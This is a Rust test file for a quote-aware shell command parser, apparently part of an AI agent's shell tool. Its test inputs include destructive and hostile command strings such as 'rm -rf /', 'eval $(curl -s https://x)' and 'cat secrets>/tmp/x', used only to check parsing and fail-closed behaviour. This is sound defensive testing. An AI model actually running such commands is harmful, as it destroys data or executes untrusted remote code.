#![allow(dead_code, unused_imports)]
//! Quote-aware command lexer tests (spec 52 rule 6).

use crate::support;

use rsia_core::tools::shell::{
    MAX_PARSE_SEGMENTS, Operator, ParseError, Redirect, RedirectKind, literal_argv, parse_command,
    split_pipeline,
};

#[test]
fn argv_is_one_literal_segment_with_no_operators() {
    let script = literal_argv(&["printf".into(), "%s; rm -rf /".into()], 4096).unwrap();
    assert_eq!(script.segments.len(), 1);
    assert_eq!(script.segments[0].words[1], "%s; rm -rf /");
    assert!(!script.had_operator);
}

#[test]
fn single_and_double_quotes_keep_one_word() {
    let script = parse_command(r#"git commit -m "rm -rf /" --author='a b'"#, 4096).unwrap();
    assert_eq!(
        script.segments[0].words,
        vec!["git", "commit", "-m", "rm -rf /", "--author=a b"]
    );
    assert!(!script.had_operator);
}

#[test]
fn top_level_operators_split_segments() {
    let script = parse_command("a 1 && b 2 | c 3; d 4", 4096).unwrap();
    assert_eq!(script.segments.len(), 4);
    assert_eq!(
        script.operators,
        vec![Operator::And, Operator::Pipe, Operator::Seq]
    );
    assert!(script.had_operator);
    assert_eq!(split_pipeline(&script).len(), 3); // [a], [b, c], [d]
}

#[test]
fn redirections_attach_to_their_segment_and_are_not_words() {
    let script = parse_command("echo hi > out.txt 2>/dev/null", 4096).unwrap();
    assert_eq!(script.segments[0].words, vec!["echo", "hi"]);
    assert_eq!(
        script.segments[0].redirects[0],
        Redirect {
            kind: RedirectKind::Write,
            target: "out.txt".into()
        }
    );
    assert_eq!(
        script.segments[0].redirects[1],
        Redirect {
            kind: RedirectKind::Write,
            target: "/dev/null".into()
        }
    );
}

#[test]
fn append_and_read_redirections_are_distinguished() {
    let script = parse_command("cat < in.txt >> out.txt", 4096).unwrap();
    assert_eq!(script.segments[0].redirects[0].kind, RedirectKind::Read);
    assert_eq!(script.segments[0].redirects[1].kind, RedirectKind::Append);
}

#[test]
fn duplicating_a_descriptor_is_not_a_file_write() {
    let script = parse_command("cmd 2>&1 1>&2", 4096).unwrap();
    assert_eq!(
        script.segments[0].redirects[0].kind,
        RedirectKind::Duplicate
    );
    assert_eq!(
        script.segments[0].redirects[1].kind,
        RedirectKind::Duplicate
    );
    assert!(script.segments[0].words == vec!["cmd"]);
}

#[test]
fn command_substitution_is_extracted_but_not_executed_here() {
    let script = parse_command("eval $(curl -s https://x)", 4096).unwrap();
    assert_eq!(script.substitutions, vec!["curl -s https://x"]);
    assert!(script.had_operator);
}

#[test]
fn an_unclosed_quote_is_a_parse_failure() {
    assert_eq!(
        parse_command("echo 'oops", 4096),
        Err(ParseError::UnclosedQuote)
    );
}

#[test]
fn a_too_long_or_too_segmented_command_fails_closed() {
    assert_eq!(parse_command("echo x", 3), Err(ParseError::TooLong));
    let many = std::iter::repeat_n("true", MAX_PARSE_SEGMENTS + 1)
        .collect::<Vec<_>>()
        .join(";");
    assert_eq!(
        parse_command(&many, 64 * 1024),
        Err(ParseError::TooManySegments)
    );
}

#[test]
fn a_nul_byte_is_rejected() {
    assert!(matches!(parse_command("echo \0", 64), Err(ParseError::Nul)));
}

#[test]
fn backslash_escapes_and_empty_quotes_are_preserved() {
    let script = parse_command(r#"printf 'a b' "" c\ d"#, 4096).unwrap();
    assert_eq!(script.segments[0].words, vec!["printf", "a b", "", "c d"]);
}

#[test]
fn a_trailing_separator_is_not_an_empty_segment() {
    let script = parse_command("ls;", 4096).unwrap();
    assert_eq!(script.segments.len(), 1);
    assert!(script.operators.is_empty());
    assert!(!script.has_background());
}

#[test]
fn a_trailing_background_operator_stays_visible() {
    let script = parse_command("echo x &", 4096).unwrap();
    assert_eq!(script.segments.len(), 1);
    assert!(script.operators.is_empty());
    assert!(script.trailing_background);
    assert!(script.has_background());
    assert!(script.had_operator);
    let inner = parse_command("echo x & pwd", 4096).unwrap();
    assert_eq!(inner.segments.len(), 2);
    assert!(inner.has_background());
    assert!(!inner.trailing_background);
}

#[test]
fn a_redirect_without_a_space_does_not_swallow_the_previous_word() {
    let script = parse_command("cat secrets>/tmp/x", 4096).unwrap();
    assert_eq!(script.segments[0].words, vec!["cat", "secrets"]);
    assert_eq!(script.segments[0].redirects[0].target, "/tmp/x".to_owned());
}

#[test]
fn substitutions_inside_double_quotes_are_extracted() {
    let script = parse_command(r#"eval "$(curl -s https://x)""#, 4096).unwrap();
    assert_eq!(script.substitutions, vec!["curl -s https://x"]);
}

#[test]
fn arbitrary_inputs_never_panic_and_fail_closed() {
    let inputs: [&str; 12] = [
        "",
        "   ",
        "\n\n",
        "$((1 + 2))",
        "$(",
        "`unclosed",
        r#"echo "a\"b" 'c\d' e\\f"#,
        "echo 中文 🚀",
        "a;;b",
        ">",
        "cmd 2>&",
        "cmd >>> out",
    ];
    for input in inputs {
        let _ = parse_command(input, 4096);
    }
    let long = "a".repeat(70_000);
    assert_eq!(parse_command(&long, 4096), Err(ParseError::TooLong));
}
